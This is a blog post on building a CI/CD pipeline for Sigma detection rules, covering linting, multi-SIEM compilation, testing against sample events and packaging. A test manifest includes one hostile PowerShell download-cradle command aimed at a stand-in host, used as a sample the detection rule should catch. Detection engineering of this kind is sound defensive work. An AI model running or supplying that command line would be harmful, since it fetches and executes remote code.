---
title: "Detection as Code: CI/CD for Sigma Rules"
date: 2026-12-05
layout: post
platform: "Blog"
writeup_type: "blog"
series: "Detection Engineering"
event_day: "Pipeline"
permalink: "/blog/detection-as-code-ci-cd-sigma/"
tags:
  - detection-engineering
  - sigma
  - ci-cd
  - siem
  - automation
---

# Detection as Code: CI/CD for Sigma Rules

Detection rules rot. They start accurate, then the environment changes: new log sources appear, field names shift between SIEM versions, attackers modify their techniques. Without a testing pipeline, stale rules produce false positives or miss threats entirely, and nobody notices until an incident review.

The fix is treating detections like software. Version control, automated validation, multi-platform compilation, and CI/CD gating. I built [detection-as-code](https://github.com/rumaiiis/detection-as-code) to demonstrate this pipeline end to end.

## Why Sigma

Sigma is the detection rule equivalent of YARA for files or Snort for network traffic. Write once in a vendor-neutral YAML format, compile to any SIEM's native query language.

A Sigma rule looks like this:

```yaml
title: Suspicious PowerShell Download Cradle
id: a8f7b3c1-2d4e-5f6a-b7c8-9d0e1f2a3b4c
status: test
description: Detects PowerShell download cradle patterns
logsource:
    category: process_creation
    product: windows
detection:
    selection_process:
        Image|endswith: '\powershell.exe'
    selection_cmdline:
        CommandLine|contains|all:
            - 'Net.WebClient'
            - 'DownloadString'
    condition: selection_process and selection_cmdline
level: high
tags:
    - attack.execution
    - attack.t1059.001
```

The same rule compiles to Splunk SPL, Elastic EQL, Microsoft Sentinel KQL, Chronicle YARA-L, and others through pySigma backends.

## The pipeline architecture

The CI/CD pipeline has four stages:

```
1. Lint      -- YAML syntax, required fields, Sigma schema validation
2. Compile   -- pySigma conversion to target SIEM formats
3. Test      -- Run compiled queries against sample log events
4. Package   -- Bundle rules per SIEM target, tag with version
```

Each stage gates the next. A rule with invalid YAML never reaches compilation. A rule that fails to compile never reaches testing. A rule that does not match its expected test samples does not ship.

## Stage 1: Lint and validate

The first check is structural. Every rule must have:

- A unique UUID (no duplicates across the rule set)
- A valid `logsource` block with category and product
- At least one detection selection
- A `condition` that references defined selections
- MITRE ATT&CK tags in the correct format (`attack.tXXXX` or `attack.tXXXX.XXX`)
- A severity level (informational, low, medium, high, critical)

The linter also catches common mistakes: selections defined but never referenced in the condition, duplicate field values in a list, and `|contains` modifiers on fields that should use `|endswith`.

```python
def validate_rule(rule: dict) -> list[str]:
    errors = []
    if not rule.get("id"):
        errors.append("Missing rule UUID")
    if not re.match(UUID_PATTERN, rule.get("id", "")):
        errors.append("Invalid UUID format")
    # ... more checks
    return errors
```

## Stage 2: Multi-SIEM compilation

pySigma handles the heavy lifting of converting Sigma rules to target formats. The pipeline compiles every rule to three targets:

**Splunk SPL:**
```
index=windows sourcetype=WinEventLog:Security 
Image="*\\powershell.exe" 
CommandLine="*Net.WebClient*" CommandLine="*DownloadString*"
```

**Microsoft Sentinel KQL:**
```
SecurityEvent
| where Image endswith "\\powershell.exe"
| where CommandLine contains "Net.WebClient" 
    and CommandLine contains "DownloadString"
```

**Elastic Query:**
```json
{
  "bool": {
    "must": [
      {"wildcard": {"process.executable": "*\\\\powershell.exe"}},
      {"wildcard": {"process.command_line": "*Net.WebClient*"}},
      {"wildcard": {"process.command_line": "*DownloadString*"}}
    ]
  }
}
```

Field mapping is where things get tricky. Sigma uses generic field names (`Image`, `CommandLine`), but each SIEM names them differently. Splunk uses `Image` and `CommandLine` with Sysmon data. Sentinel uses `NewProcessName` and `CommandLine` with SecurityEvent. Elastic uses `process.executable` and `process.command_line` with ECS.

pySigma pipelines handle these mappings, but they are not perfect. Custom log sources and non-standard field names require pipeline customization per environment.

## Stage 3: Test against sample events

This is the stage most detection-as-code implementations skip. Compilation succeeding does not mean the rule works. The compiled query might match nothing because field mappings are wrong, or it might match everything because the condition logic is too broad.

Each rule ships with a test manifest: a YAML file mapping rule IDs to sample log events that should and should not trigger.

```yaml
- rule: a8f7b3c1-2d4e-5f6a-b7c8-9d0e1f2a3b4c
  should_match:
    - source: sysmon_process_create
      data:
        Image: 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
        CommandLine: 'powershell -ep bypass -c (New-Object Net.WebClient).DownloadString("https://malware.test/payload")'
  should_not_match:
    - source: sysmon_process_create
      data:
        Image: 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
        CommandLine: 'powershell Get-Process'
```

The test runner loads each sample event, evaluates the compiled rule against it, and reports pass/fail. A `should_match` sample that does not trigger is a false negative. A `should_not_match` sample that triggers is a false positive.

## Stage 4: Package and version

Rules that pass all stages get packaged per SIEM target. The output is a directory structure:

```
output/
  splunk/
    powershell_download_cradle.spl
    suspicious_scheduled_task.spl
  sentinel/
    powershell_download_cradle.kql
    suspicious_scheduled_task.kql
  elastic/
    powershell_download_cradle.json
    suspicious_scheduled_task.json
```

Each build tags the commit with the SIEM target count and a summary of changes (new rules, modified rules, removed rules).

## GitHub Actions workflow

The full pipeline runs on every push and pull request:

```yaml
on:
  push:
    paths: ['rules/**', 'tests/**']
  pull_request:
    paths: ['rules/**', 'tests/**']

jobs:
  validate:
    steps:
      - uses: actions/checkout@v4
      - run: pip install -e ".[dev]"
      - run: pytest tests/ -v --tb=short
```

Pull requests that add or modify rules get automatic validation. Reviewers see whether the rule compiles cleanly, matches its test samples, and does not break existing rules. No manual testing needed.

## Lessons from running this

Three things I learned building the pipeline:

**Field mapping is the hardest part.** Sigma's generic field names are powerful for portability but fragile in practice. Every environment has custom log sources, renamed fields, and edge cases that standard pySigma pipelines do not cover. Budget time for pipeline customization.

**Test coverage matters more than rule count.** A 200-rule repository with no tests is less valuable than 50 rules with comprehensive test manifests. The tests catch regressions when you update detection logic or change field mappings.

**Start with high-fidelity rules.** It is tempting to convert every public Sigma rule into your repository. Resist this. Start with 10-20 rules you understand deeply, add comprehensive tests, then expand. Quality over quantity.

Source: [detection-as-code](https://github.com/rumaiiis/detection-as-code)
